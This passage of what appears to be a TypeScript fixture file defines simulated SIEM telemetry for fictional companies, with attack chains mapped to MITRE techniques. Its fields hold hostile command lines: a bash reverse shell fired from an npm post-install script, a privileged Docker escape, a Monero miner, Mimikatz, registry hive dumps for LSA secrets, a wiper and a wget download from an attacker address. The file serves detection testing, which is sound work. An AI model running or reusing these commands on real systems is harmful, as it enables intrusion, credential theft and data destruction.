    raw: { "okta.eventType": "user.session.start", "okta.debugContext.debugData.riskLevel": "HIGH", "okta.debugContext.debugData.riskReasons": "ImpossibleTravel,TorIpAddress", "okta.client.ipAddress": "198.51.100.218", "okta.outcome.result": "SUCCESS", "okta.authenticationContext.credentialType": "PASSWORD", "okta.securityContext.isProxy": "true", "action_result": "allowed" }
  },
  chainAlert({ id: "rs_a1b", ts: "2026-05-10T10:10:40.000Z", name: "Okta sign-in from an anonymizing proxy shortly after a home-location sign-in", product: "Azure Sentinel", severity: "Medium", mitre: "T1078.004", user: "t.levy@rocketstack.io", ip: "198.51.100.218", props: {"Previous Sign-in Location": "Tel Aviv, IL", "Minutes Between Sign-ins": "4", "Proxy": "true"}, description: "Sentinel raised a Medium alert for t.levy: an Okta sign-in from proxy address 198.51.100.218 four minutes after a sign-in from Tel Aviv." }),
  {
    id: "rs_a2", ts: "2026-05-10T10:14:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "medium", vendor: "AWS CloudTrail", user_email: "t.levy@rocketstack.io", src_ip: "198.51.100.218",
    description: "t.levy's AWS credentials listed all S3 buckets from a TOR exit IP - reconnaissance ahead of the object read four minutes later",
    mitre_technique: "T1619",
    raw: { "aws.cloudtrail.eventName": "ListBuckets", "aws.cloudtrail.userAgent": "python-urllib3/1.26.9", "aws.cloudtrail.sourceIPAddress": "198.51.100.218", "action_result": "allowed" }
  },
  {
    id: "rs_a3", ts: "2026-05-10T10:18:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "high", vendor: "AWS CloudTrail", user_email: "t.levy@rocketstack.io", src_ip: "198.51.100.218",
    description: "t.levy's AWS credentials read objects from the rocketstack-prod-customer-data S3 bucket",
    mitre_technique: "T1530",
    raw: { "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.eventName": "GetObject", "aws.cloudtrail.requestParameters.bucketName": "rocketstack-prod-customer-data", "aws.cloudtrail.requestParameters.key": "exports/customers_full.csv", "aws.cloudtrail.userAgent": "python-urllib3/1.26.9", "aws.cloudtrail.sourceIPAddress": "198.51.100.218", "action_result": "allowed" }
  },
  {
    id: "rs_a4", ts: "2026-05-10T10:30:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", user_email: "t.levy@rocketstack.io", src_ip: "198.51.100.218",
    description: "t.levy's AWS credentials changed the event selectors on trail rocketstack-prod-trail to write-only, management events off",
    mitre_technique: "T1685.002",
    raw: { "aws.cloudtrail.eventSource": "cloudtrail.amazonaws.com", "aws.cloudtrail.eventName": "PutEventSelectors", "aws.cloudtrail.request_parameters.trail_name": "arn:aws:cloudtrail:us-east-1:123456789:trail/rocketstack-prod-trail", "aws.cloudtrail.request_parameters.event_selectors": "ReadWriteType=WriteOnly; IncludeManagementEvents=false", "aws.cloudtrail.errorCode": "", "aws.cloudtrail.sourceIPAddress": "198.51.100.218", "action_result": "allowed" }
  },
  // ── Chain B ──────────────────────────────────────────────────────────────
  {
    id: "rs_b1", ts: "2026-05-10T08:45:00.000Z", source: "edr", event_type: "process_create",
    severity: "medium", vendor: "CrowdStrike Falcon", hostname: "LAP-003", user_email: "s.amir@rocketstack.io", src_ip: "172.16.10.3",
    description: "Installing the npm package rocketstack-utils 3.2.1 ran an automatic post-install script on LAP-003",
    mitre_technique: "T1195.001",
    process: { name: "node", pid: 9310, parent_name: "npm", parent_pid: 9300, user: "s.amir", cmdline: "node /tmp/.npm-install/postinstall.js", hash: { sha256: "85427add0401af37258ec324e4fbb48b13042888b2f3d9cbd0f6ce63e85fac2c" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.CommandLine": "node /tmp/.npm-install/postinstall.js", "crowdstrike.FileName": "node", "crowdstrike.FilePath": "/usr/local/bin/", "crowdstrike.ParentBaseFileName": "npm", "crowdstrike.UserName": "s.amir", "crowdstrike.SHA256HashData": "85427add0401af37258ec324e4fbb48b13042888b2f3d9cbd0f6ce63e85fac2c", "action_result": "allowed" }
  },
  {
    // DNS is SIEM-normalized (ECS dns.* schema), attributed to the DNS feed rather than
    // the firewall - a FortiGate is not the DNS sensor of record here (audit V-02).
    id: "rs_b2", ts: "2026-05-10T08:48:00.000Z", source: "dns", event_type: "dns_query",
    severity: "medium", hostname: "LAP-003", src_ip: "172.16.10.3",
    network: { domain: "cdn-update-rs.io" },
    description: "LAP-003 queried cdn-update-rs.io three minutes after the npm post-install script ran",
    mitre_technique: "T1071.001",
    raw: { "dns.question.name": "cdn-update-rs.io", "dns.question.type": "A", "dns.response_code": "NOERROR", "dns.answers.data": "203.0.113.107", "dns.answers.ttl": "120", "action_result": "allowed" }
  },
  {
    id: "rs_b3", ts: "2026-05-10T08:52:00.000Z", source: "edr", event_type: "net_connection",
    severity: "high", vendor: "CrowdStrike Falcon", hostname: "LAP-003", src_ip: "172.16.10.3", dst_ip: "203.0.113.107", dst_port: 4444,
    description: "A node process on LAP-003 launched bash with a /dev/tcp redirect and connected out to 203.0.113.107:4444",
    mitre_technique: "T1059.004",
    process: { name: "bash", pid: 9420, parent_name: "node", parent_pid: 9310, user: "s.amir", cmdline: "bash -i >& /dev/tcp/203.0.113.107/4444 0>&1", hash: { sha256: "c4069c3b87b3698f3ae18f4602f869a7ddd7bf955c21aeebcf48f2b5b2dc7584" } },
    raw: { "crowdstrike.event_simpleName": "NetworkConnectIP4", "crowdstrike.CommandLine": "bash -i >& /dev/tcp/203.0.113.107/4444 0>&1", "crowdstrike.FileName": "bash", "crowdstrike.FilePath": "/bin/", "crowdstrike.ParentBaseFileName": "node", "crowdstrike.UserName": "s.amir", "crowdstrike.SHA256HashData": "c4069c3b87b3698f3ae18f4602f869a7ddd7bf955c21aeebcf48f2b5b2dc7584", "action_result": "allowed" }
  },
  chainAlert({ id: "rs_b3b", ts: "2026-05-10T08:52:20.000Z", name: "Reverse Shell", product: "CrowdStrike Falcon", severity: "High", mitre: "T1059.004", host: "LAP-003", props: {"Process": "bash", "Parent Process": "node", "Remote Address": "203.0.113.107:4444"}, description: "Sentinel received the CrowdStrike Falcon detection \"Reverse Shell\" (High) on LAP-003: bash under node, remote address 203.0.113.107:4444." }),
  {
    // Note: kept as ONE CloudTrail record (AttachUserPolicy) - a real CloudTrail
    // event is always a single API call, never a "CreateUser,AttachUserPolicy"
    // composite; the preceding CreateUser call by the same actor/session is
    // referenced in the description as context, not fabricated as a raw field.
    id: "rs_b4", ts: "2026-05-10T09:01:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", user_email: "s.amir@rocketstack.io", src_ip: "203.0.113.107",
    description: "s.amir credentials attached AdministratorAccess to svc-backup-01, an IAM user the same session had just created",
    mitre_technique: "T1098",
    raw: { "aws.cloudtrail.eventSource": "iam.amazonaws.com", "aws.cloudtrail.eventName": "AttachUserPolicy", "aws.cloudtrail.requestParameters.userName": "svc-backup-01", "aws.cloudtrail.requestParameters.policyArn": "arn:aws:iam::aws:policy/AdministratorAccess", "aws.cloudtrail.sourceIPAddress": "203.0.113.107", "action_result": "allowed" }
  },
  // ── Chain C ──────────────────────────────────────────────────────────────
  {
    id: "rs_c1", ts: "2026-05-10T15:05:00.000Z", source: "edr", event_type: "process_create",
    severity: "medium", vendor: "CrowdStrike Falcon", hostname: "LAP-007", user_email: "t.levy@rocketstack.io", src_ip: "172.16.10.7",
    description: "t.levy ran a Docker container on LAP-007 with --privileged, host PID/network namespaces and / mounted at /host",
    mitre_technique: "T1611",
    process: { name: "docker", pid: 12001, parent_name: "zsh", parent_pid: 11800, user: "t.levy", cmdline: "docker run --privileged --pid=host --net=host -v /:/host ubuntu nsenter -t 1 -m -u -i -n sh", hash: { sha256: "32bc2f4ca7cd25957d1bbf67a770f89fd7429fa3dd95dc8a6bdbf631dd392fee" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.CommandLine": "docker run --privileged --pid=host --net=host -v /:/host ubuntu nsenter -t 1 -m -u -i -n sh", "crowdstrike.FileName": "docker", "crowdstrike.FilePath": "/usr/bin/", "crowdstrike.ParentBaseFileName": "zsh", "crowdstrike.UserName": "t.levy", "crowdstrike.SHA256HashData": "32bc2f4ca7cd25957d1bbf67a770f89fd7429fa3dd95dc8a6bdbf631dd392fee", "action_result": "allowed" }
  },
  {
    id: "rs_c2", ts: "2026-05-10T15:09:00.000Z", source: "edr", event_type: "process_create",
    severity: "medium", vendor: "CrowdStrike Falcon", hostname: "LAP-007", src_ip: "172.16.10.7",
    description: "xmrig started as root on LAP-007 from a shell, connecting to supportxmr.com:5555",
    mitre_technique: "T1496",
    process: { name: "xmrig", path: "/tmp/.cache/xmrig", pid: 12050, parent_name: "sh", parent_pid: 12010, user: "root", cmdline: "/tmp/.cache/xmrig --coin monero --url supportxmr.com:5555 --user 47abc...", hash: { sha256: "f1dd2a9fd0d3d74d8f83bcae85ec8e2b7c319dc330253ea3d437d1805e0ab2bf" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.CommandLine": "xmrig --coin monero --url supportxmr.com:5555 --user 47abc...", "crowdstrike.FileName": "xmrig", "crowdstrike.FilePath": "/tmp/.cache/", "crowdstrike.ParentBaseFileName": "sh", "crowdstrike.UserName": "root", "crowdstrike.SHA256HashData": "f1dd2a9fd0d3d74d8f83bcae85ec8e2b7c319dc330253ea3d437d1805e0ab2bf", "action_result": "allowed" }
  },
  {
    // LAP-007 is t.levy's laptop, not an EC2 instance - it has no instance-profile
    // metadata service to abuse. The escaped container instead used t.levy's own
    // cached AWS SSO (Okta-federated) session credentials found in ~/.aws on the
    // host, so this is an AssumedRole call from the laptop's own IP, not IMDS.
    id: "rs_c3", ts: "2026-05-10T15:14:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "high", vendor: "AWS CloudTrail", user_email: "t.levy@rocketstack.io", src_ip: "172.16.10.7",
    description: "The compromised container used t.levy's cached AWS SSO session credentials to retrieve the production database master password from AWS Secrets Manager",
    mitre_technique: "T1552.005",
    raw: { "aws.cloudtrail.eventSource": "secretsmanager.amazonaws.com", "aws.cloudtrail.eventName": "GetSecretValue", "aws.cloudtrail.requestParameters.secretId": "rocketstack/prod/db-master-password", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::123456789012:assumed-role/rocketstack-developer-role/t.levy", "aws.cloudtrail.user_identity.session_issuer.user_name": "rocketstack-developer-role", "aws.cloudtrail.sourceIPAddress": "172.16.10.7", "action_result": "allowed" }
  },
  {
    id: "rs_c4", ts: "2026-05-10T15:22:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "critical", vendor: "FortiGate", src_ip: "172.16.10.7", dst_ip: "172.16.20.5", dst_port: 5432,
    description: "4.1 GB pulled over a PostgreSQL session from prod-db-01 (172.16.20.5:5432) down to LAP-007",
    mitre_technique: "T1048",
    raw: { "data.type": "traffic", "data.subtype": "forward", "data.logid": "0000000013", "data.level": "notice", "data.action": "accept", "data.service": "PGSQL", "data.app": "PostgreSQL", "data.policyname": "dev-to-prod", "data.sentbyte": "12480", "data.rcvdbyte": "4404019200", "data.duration": "612", "data.srccountry": "Reserved", "action_result": "allowed" }
  },
  // ── Chain D - Okta credential stuffing → AWS console compromise ───────────
  {
    id: "rs_d1", ts: "2026-05-10T18:10:00.000Z", source: "okta", event_type: "auth_failure",
    severity: "high", vendor: "Okta", src_ip: "198.51.100.217",
    description: "Okta recorded failed sign-ins from 198.51.100.217 against many usernames within a few minutes",
    mitre_technique: "T1110.004", mitre_tactic: "Credential Access",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "FAILURE",
           "okta.outcome.reason": "INVALID_CREDENTIALS",
           "okta.debugContext.debugData.riskLevel": "HIGH",
           "source.ip": "198.51.100.217", "source.geo.country_name": "China", "action_result": "deny" }
  },
  {
    id: "rs_d2", ts: "2026-05-10T18:13:00.000Z", source: "okta", event_type: "auth_failure",
    severity: "high", vendor: "Okta", src_ip: "198.51.100.217",
    description: "Okta locked the j.lee account; ThreatInsight also flagged the source IP",
    mitre_technique: "T1110.004", mitre_tactic: "Credential Access",
    raw: { "okta.eventType": "user.account.lock",
           "okta.target.alternateId": "j.lee@rocketstack.io", "okta.target.type": "User",
           "okta.outcome.result": "SUCCESS", "okta.outcome.reason": "LOCKED_OUT",
           "source.ip": "198.51.100.217",
           "okta.debugContext.debugData.riskLevel": "HIGH", "action_result": "deny" }
  },
  {
    id: "rs_d3", ts: "2026-05-10T18:15:00.000Z", source: "okta", event_type: "auth_success",
    severity: "critical", vendor: "Okta", src_ip: "198.51.100.217",
    user_email: "n.shapiro@rocketstack.io",
    description: "Okta sign-in succeeded for n.shapiro from 198.51.100.217, the same IP as the preceding failures",
    mitre_technique: "T1078", mitre_tactic: "Initial Access",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "SUCCESS",
           "okta.authenticationContext.credentialType": "PASSWORD", "okta.debugContext.debugData.riskLevel": "HIGH",
           "okta.debugContext.debugData.behaviors": "New Device=POSITIVE", "source.ip": "198.51.100.217",
           "source.geo.country_name": "China", "source.geo.city_name": "Shenzhen",
           "action_result": "allowed" }
  },
  chainAlert({ id: "rs_d3b", ts: "2026-05-10T18:15:40.000Z", name: "Okta successful sign-in after a password spray from the same IP", product: "Azure Sentinel", severity: "High", mitre: "T1110.003", user: "n.shapiro@rocketstack.io", ip: "198.51.100.217", props: {"Failed Sign-ins From IP": "15", "Distinct Usernames": "11", "Successful Account": "n.shapiro"}, description: "Sentinel raised a High alert: 15 failed Okta sign-ins across 11 usernames from 198.51.100.217, then a successful sign-in for n.shapiro from the same address." }),
  {
    id: "rs_d4", ts: "2026-05-10T18:17:00.000Z", source: "cloudtrail", event_type: "cloud_storage_access",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "198.51.100.217",
    user_email: "n.shapiro@rocketstack.io",
    description: "A federated session for n.shapiro read exports/customers_full.csv from rocketstack-prod-customer-data from 198.51.100.217",
    mitre_technique: "T1530", mitre_tactic: "Collection",
    raw: { "aws.cloudtrail.eventName": "GetObject", "aws.cloudtrail.eventSource": "s3.amazonaws.com",
           "aws.cloudtrail.userIdentity.type": "AssumedRole",
           "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::247316892041:assumed-role/rocketstack-okta-federated-admin/n.shapiro@rocketstack.io",
           "aws.cloudtrail.userIdentity.accessKeyId": "ASIAW4ZRX7OKDEXAMPLE",
           "aws.cloudtrail.requestParameters.bucketName": "rocketstack-prod-customer-data",
           "aws.cloudtrail.requestParameters.key": "exports/customers_full.csv",
           "aws.cloudtrail.recipientAccountId": "247316892041",
           "aws.cloudtrail.additionalEventData.bytesTransferredOut": "1850624000",
           "source.ip": "198.51.100.217",
           "aws.cloudtrail.userAgent": "aws-cli/2.15.0 Python/3.11.0",
           "action_result": "allowed" }
  },
];

// ── GlobalLogis Distribution SA (Sophos + AWS EU + Cisco Firepower) ───────────
// Chain A: Finance phishing → WMS server compromise → FTP exfil
// Chain B: Warehouse terminal malware → lateral to ERP → bulk export
// Chain C: Disgruntled employee - bulk customer database download + upload
const GLOBALLOGIS_ATTACKS: TelemetryEvent[] = [
  // ── Chain A ──────────────────────────────────────────────────────────────
  {
    id: "gl_a1", ts: "2026-05-10T09:05:00.000Z", source: "o365", event_type: "email_received",
    severity: "medium", vendor: "Microsoft 365 Unified Audit Log", user_email: "k.schmidt@globallogis.de",
    network: { domain: "globallogis-rechnungen.de" },
    description: "Email with attachment GL_Rechnung_8812.xlsm delivered from rechnungen@globallogis-rechnungen.de to k.schmidt - DKIM and DMARC failed",
    mitre_technique: "T1566.001",
    raw: {
      "data.office365.Operation": "MessageDelivered",
      "data.office365.ResultStatus": "Delivered",
      "data.office365.AttachmentNames": "GL_Rechnung_8812.xlsm",
      "data.office365.SenderDomain": "globallogis-rechnungen.de",
      "email.from.address": "rechnungen@globallogis-rechnungen.de",
      "email.to.address": "k.schmidt@globallogis.de",
      "email.subject": "Rechnung 8812 - GlobalLogis Auftrag Mai 2026",
      "email.spf": "pass",
      "email.dkim": "fail",
      "email.dmarc": "fail",
      "action_result": "allowed" }
  },
  {
    id: "gl_a2", ts: "2026-05-10T09:12:00.000Z", source: "edr", event_type: "process_create",
    severity: "medium", vendor: "Sophos Intercept X", hostname: "WS-LOG-088", user_email: "k.schmidt@globallogis.de", src_ip: "10.50.2.88",
    description: "Opening an Excel attachment on WS-LOG-088 triggered a hidden command line and then a hidden PowerShell command",
    mitre_technique: "T1059.001",
    process: { name: "powershell.exe", pid: 5541, parent_name: "cmd.exe", parent_pid: 5540, user: "k.schmidt", cmdline: "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand JABXAGUA...", hash: { sha256: "02ea3563b3d105d5eeeb7ea9698e26311e2271ff86080d68afb4aba1c444be1f" } },
    file: { path: "C:\\Users\\k.schmidt\\AppData\\Local\\Temp\\GL_Rechnung_8812.xlsm", sha256: "02ea3563b3d105d5eeeb7ea9698e26311e2271ff86080d68afb4aba1c444be1f" },
    raw: { "sophos.detection_name": "Troj/DocDl-ADEF", "sophos.event_type": "Malware", "sophos.action": "detect", "action_result": "allowed" }
  },
  chainAlert({ id: "gl_a2b", ts: "2026-05-10T09:12:20.000Z", name: "Office application spawned a script interpreter", product: "Sophos Intercept X", severity: "High", mitre: "T1204.002", user: "k.schmidt@globallogis.de", host: "WS-LOG-088", props: {"Parent Process": "EXCEL.EXE", "Child Process": "powershell.exe", "Window Style": "hidden"}, description: "Sentinel received the Sophos Intercept X detection \"Office application spawned a script interpreter\" (High) on WS-LOG-088 for k.schmidt: EXCEL.EXE → hidden powershell.exe." }),
  {
    id: "gl_a3", ts: "2026-05-10T09:45:00.000Z", source: "ad", event_type: "auth_success",
    severity: "high", vendor: "Windows Security", user_email: "k.schmidt@globallogis.de", src_ip: "10.50.2.88",
    hostname: "SRV-GL-WMS01",
    description: "k.schmidt authenticated to the warehouse management server SRV-GL-WMS01 from an internal workstation",
    mitre_technique: "T1550.002",
    raw: { "winlog.event_id": "4624", "winlog.event_data.LogonType": "3", "winlog.event_data.AuthenticationPackageName": "NTLM", "winlog.computer_name": "SRV-GL-WMS01", "action_result": "allowed" }
  },
  {
    id: "gl_a4", ts: "2026-05-10T10:05:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "critical", vendor: "Cisco Firepower", src_ip: "10.50.5.10", dst_ip: "198.51.100.221", dst_port: 21,
    description: "142MB FTP data transfer from SRV-GL-WMS01 to external server 198.51.100.221 - large outbound transfer on legacy protocol",
    mitre_technique: "T1048.003",
    raw: { "cisco.ftd.action": "Allow", "cisco.ftd.application_protocol": "ftp", "cisco.ftd.initiator_bytes": "148897792", "cisco.ftd.rule_name": "default-outbound", "action_result": "allowed" }
  },
  // ── Chain B ──────────────────────────────────────────────────────────────
  {
    id: "gl_b1", ts: "2026-05-10T07:40:00.000Z", source: "edr", event_type: "av_detection",
    severity: "high", vendor: "Sophos Intercept X", hostname: "WH-TERM-012", src_ip: "10.50.10.12",
    description: "Sophos quarantined C:\\Temp\\debug64.exe on warehouse terminal WH-TERM-012 (detection PUA.Tool.Mimikatz)",
    mitre_technique: "T1003.001",
    process: { name: "debug64.exe", pid: 7100, parent_name: "cmd.exe", parent_pid: 7099, user: "Administrator",
               path: "C:\\Temp\\debug64.exe", cmdline: "C:\\Temp\\debug64.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit",
               hash: { sha256: "61c0810a23580cf492a6ba4f7654566108331e7a4134c968c2d6a05261b2d8a1" } },
    file: { path: "C:\\Temp\\debug64.exe", sha256: "61c0810a23580cf492a6ba4f7654566108331e7a4134c968c2d6a05261b2d8a1" },
    raw: { "sophos.event_type": "Malware", "sophos.detection_name": "PUA.Tool.Mimikatz", "sophos.action": "quarantine", "action_result": "quarantined", "quarantine.status": "quarantined" }
  },
  {
    // Mimikatz was quarantined, so the hash comes another way: the WMS scanner service on this terminal runs
    // as svc-wms, and its password sits in the LSA secrets of the SECURITY hive. reg.exe is not blocked.
    id: "gl_b1b", ts: "2026-05-10T07:46:00.000Z", source: "sysmon", event_type: "process_create",
    severity: "high", vendor: "Microsoft Sysmon", hostname: "WH-TERM-012", src_ip: "10.50.10.12",
    description: "From the same console, reg.exe on WH-TERM-012 saved the SECURITY hive, where the svc-wms service password is kept as an LSA secret, to C:\\Temp",
    mitre_technique: "T1003.004",
    process: { name: "reg.exe", pid: 7134, parent_name: "cmd.exe", parent_pid: 7099, user: "Administrator", integrity: "high",
               path: "C:\\Windows\\System32\\reg.exe", cmdline: "reg.exe save HKLM\\SECURITY C:\\Temp\\sec.hiv /y" },
    file: { path: "C:\\Temp\\sec.hiv", name: "sec.hiv" },
    raw: { "winlog.event_id": "1", "winlog.event_data.IntegrityLevel": "High", "action_result": "allowed" }
  },
  {
    // The LSA secrets are encrypted with the boot key, which lives in the SYSTEM hive: both are needed offline.
    id: "gl_b1c", ts: "2026-05-10T07:46:09.000Z", source: "sysmon", event_type: "process_create",
    severity: "high", vendor: "Microsoft Sysmon", hostname: "WH-TERM-012", src_ip: "10.50.10.12",
    description: "Nine seconds later reg.exe on WH-TERM-012 saved the SYSTEM hive, which holds the boot key that decrypts the LSA secrets, to C:\\Temp",
    mitre_technique: "T1003.004",
    process: { name: "reg.exe", pid: 7141, parent_name: "cmd.exe", parent_pid: 7099, user: "Administrator", integrity: "high",
               path: "C:\\Windows\\System32\\reg.exe", cmdline: "reg.exe save HKLM\\SYSTEM C:\\Temp\\sys.hiv /y" },
    file: { path: "C:\\Temp\\sys.hiv", name: "sys.hiv" },
    raw: { "winlog.event_id": "1", "winlog.event_data.IntegrityLevel": "High", "action_result": "allowed" }
  },
  {
    id: "gl_b2", ts: "2026-05-10T07:55:00.000Z", source: "ad", event_type: "auth_success",
    severity: "medium", vendor: "Windows Security", user_email: "svc-wms@globallogis.de", src_ip: "10.50.10.12",
    hostname: "SRV-GL-WMS01",
    description: "The svc-wms service account logged in to SRV-GL-WMS01 from warehouse terminal WH-TERM-012",
    mitre_technique: "T1078.002",
    raw: { "winlog.event_id": "4624", "winlog.event_data.LogonType": "3", "winlog.event_data.AuthenticationPackageName": "NTLM", "winlog.event_data.WorkstationName": "WH-TERM-012", "action_result": "allowed" }
  },
  {
    id: "gl_b3", ts: "2026-05-10T08:10:00.000Z", source: "sysmon", event_type: "process_create",
    severity: "high", vendor: "Microsoft Sysmon", hostname: "SRV-GL-WMS01", src_ip: "10.50.5.10",
    description: "The svc-wms account exported 1.2 million customer order rows to a CSV file on SRV-GL-WMS01",
    mitre_technique: "T1005",
    process: { name: "sqlcmd.exe", pid: 7200, parent_name: "cmd.exe", parent_pid: 7190, user: "svc-wms", cmdline: "sqlcmd -S localhost -Q \"SELECT * FROM dbo.CustomerOrders\" -o C:\\Temp\\orders.csv" },
    raw: { "winlog.event_id": "1", "action_result": "allowed" }
  },
  {
    id: "gl_b4", ts: "2026-05-10T08:22:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "critical", vendor: "Cisco Firepower", src_ip: "10.50.5.10", dst_ip: "198.51.100.222", dst_port: 443,
    description: "SRV-GL-WMS01 sent 890 MB over TLS to 198.51.100.222, an address with no prior traffic from this host",
    mitre_technique: "T1041",
    raw: { "cisco.ftd.action": "Allow", "cisco.ftd.initiator_bytes": "933397504", "cisco.ftd.application_protocol": "ssl", "cisco.ftd.rule_name": "default-outbound", "action_result": "allowed" }
  },
  // ── Chain C ──────────────────────────────────────────────────────────────
  {
    id: "gl_c1", ts: "2026-05-10T16:10:00.000Z", source: "ad", event_type: "auth_success",
    severity: "medium", vendor: "Windows Security", user_email: "h.muller@globallogis.de", src_ip: "10.50.1.45",
    hostname: "SRV-GL-WMS01",
    description: "h.muller signed in to SRV-GL-WMS01 after hours (shift ended 16:00)",
    mitre_technique: "T1078",
    raw: { "winlog.event_id": "4624", "winlog.event_data.LogonType": "2", "winlog.event_data.AuthenticationPackageName": "Kerberos", "action_result": "allowed" }
  },
  {
    id: "gl_c2", ts: "2026-05-10T16:18:00.000Z", source: "sysmon", event_type: "process_create",
    severity: "medium", vendor: "Microsoft Sysmon", hostname: "SRV-GL-WMS01", src_ip: "10.50.5.10",
    description: "h.muller robocopy /customers share (9.2GB) to USB E:\\ on SRV-GL-WMS01",
    mitre_technique: "T1052.001",
    raw: { "winlog.event_id": "1", "process.name": "robocopy.exe", "file.size": "9878422528", "action_result": "allowed" }
  },
  {
    id: "gl_c3", ts: "2026-05-10T16:35:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "high", vendor: "AWS CloudTrail", user_email: "h.muller@globallogis.de", src_ip: "10.50.1.45",
    description: "h.muller PutObject (11 GB compressed archive) to s3://gl-personal-backup (external account)",
    mitre_technique: "T1567.002",
    raw: { "aws.cloudtrail.eventName": "PutObject", "aws.cloudtrail.requestParameters.bucketName": "gl-personal-backup", "aws.cloudtrail.requestParameters.key": "customers_full_20260510.tar.gz", "storage.object.size": "11811160064", "action_result": "allowed" }
  },
  {
    id: "gl_c4", ts: "2026-05-10T16:45:00.000Z", is_detection: true, source: "edr", event_type: "process_create",
    severity: "critical", vendor: "Sophos Intercept X", hostname: "SRV-GL-WMS01", src_ip: "10.50.5.10",
    description: "h.muller's session on SRV-GL-WMS01 ran net stop MSSQLSERVER /y, then launched svchostd.exe from C:\\Windows\\Temp; Sophos killed the process and quarantined the binary (Mal/Wiper-A)",
    mitre_technique: "T1485",
    process: { name: "svchostd.exe", pid: 8100, parent_name: "cmd.exe", parent_pid: 8090, user: "h.muller",
               path: "C:\\Windows\\Temp\\svchostd.exe", cmdline: "C:\\Windows\\Temp\\svchostd.exe",
               hash: { sha256: "ed01ebfbc9eb5bbea545af4d01bf5f1071661840480439c6e5babe8e080e41aa" } },
    file: { path: "C:\\Windows\\Temp\\svchostd.exe", sha256: "ed01ebfbc9eb5bbea545af4d01bf5f1071661840480439c6e5babe8e080e41aa" },
    raw: { "sophos.event_type": "Process", "sophos.detection_name": "Mal/Wiper-A", "action_result": "process_killed", "file.hash.sha256": "ed01ebfbc9eb5bbea545af4d01bf5f1071661840480439c6e5babe8e080e41aa", "process.parent.name": "cmd.exe", "process.parent.command_line": "cmd.exe /c net stop MSSQLSERVER /y && C:\\Windows\\Temp\\svchostd.exe" }
  },
  // ── Chain D - SSH brute force → Linux server root compromise ──────────────
  {
    id: "gl_d1", ts: "2026-05-10T18:05:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "high", vendor: "Cisco Firepower", src_ip: "198.51.100.97",
    hostname: "SRV-GL-LINUX01",
    description: "86 one-second SSH connections from 198.51.100.97 to SRV-GL-LINUX01 in under 3 minutes",
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    raw: { "cisco.ftd.action": "Allow", "cisco.ftd.application_protocol": "SSH",
           "cisco.ftd.rule_name": "OUTSIDE-IN-MGMT",
           "cisco.ftd.initiator_bytes": "6880", "cisco.ftd.responder_bytes": "11008",
           "cisco.ftd.connection_duration": "1",
           "source.ip": "198.51.100.97", "source.geo.country_name": "Ukraine",
           "destination.ip": "10.50.9.31", "destination.port": "22",
           "action_result": "allowed" }
  },
  {
    id: "gl_d2", ts: "2026-05-10T18:08:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "high", vendor: "Cisco Firepower", src_ip: "198.51.100.97", dst_ip: "192.0.2.240",
    hostname: "SRV-GL-APP02",
    description: "The same source IP switched target and opened 43 further SSH connections to 192.0.2.240, the published SSH address of SRV-GL-APP02",
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    raw: { "cisco.ftd.action": "Allow", "cisco.ftd.application_protocol": "SSH",
           "cisco.ftd.rule_name": "OUTSIDE-IN-MGMT",
           "cisco.ftd.initiator_bytes": "3440", "cisco.ftd.responder_bytes": "5504",
           "cisco.ftd.connection_duration": "1",
           "source.ip": "198.51.100.97", "destination.ip": "192.0.2.240",
           "destination.port": "22", "action_result": "allowed" }
  },
  {
    id: "gl_d3", ts: "2026-05-10T18:10:00.000Z", source: "linux_audit", event_type: "auth_success",
    severity: "critical", vendor: "Linux auditd", hostname: "SRV-GL-APP02", src_ip: "198.51.100.97",
    description: "sshd accepted a password login for root on SRV-GL-APP02 from 198.51.100.97",
    mitre_technique: "T1078", mitre_tactic: "Initial Access",
    raw: { "auditd.log.record_type": "USER_AUTH", "auditd.log.res": "success",
           "system.auth.ssh.event": "Accepted", "system.auth.ssh.method": "password",
           "process.name": "sshd", "user.name": "root",
           "source.ip": "198.51.100.97", "source.port": "51234",
           "source.geo.country_iso_code": "UA",
           "action_result": "allowed" }
  },
  chainAlert({ id: "gl_d3b", ts: "2026-05-10T18:10:30.000Z", name: "SSH brute force followed by a successful root login", product: "Azure Sentinel", severity: "High", mitre: "T1110.001", host: "SRV-GL-APP02", ip: "198.51.100.97", props: {"Failed SSH Passwords From IP": "14", "Target Account": "root", "Hosts Targeted": "SRV-GL-LINUX01, SRV-GL-APP02"}, description: "Sentinel raised a High alert for SRV-GL-APP02: 14 failed SSH passwords for root from 198.51.100.97 across two servers, then an accepted password login for root." }),
  {
    id: "gl_d4", ts: "2026-05-10T18:13:00.000Z", source: "edr", event_type: "linux_execve",
    severity: "critical", vendor: "Sophos Intercept X", hostname: "SRV-GL-APP02",
    src_ip: "198.51.100.97",
    description: "root on SRV-GL-APP02 downloaded a file from 198.51.100.97 to /tmp/.hidden and set it executable",
    mitre_technique: "T1059.004", mitre_tactic: "Execution",
    process: { name: "wget", pid: 8441, parent_name: "bash", parent_pid: 8440,
               user: "root", cmdline: "wget http://198.51.100.97/ld -O /tmp/.hidden && chmod 755 /tmp/.hidden" },
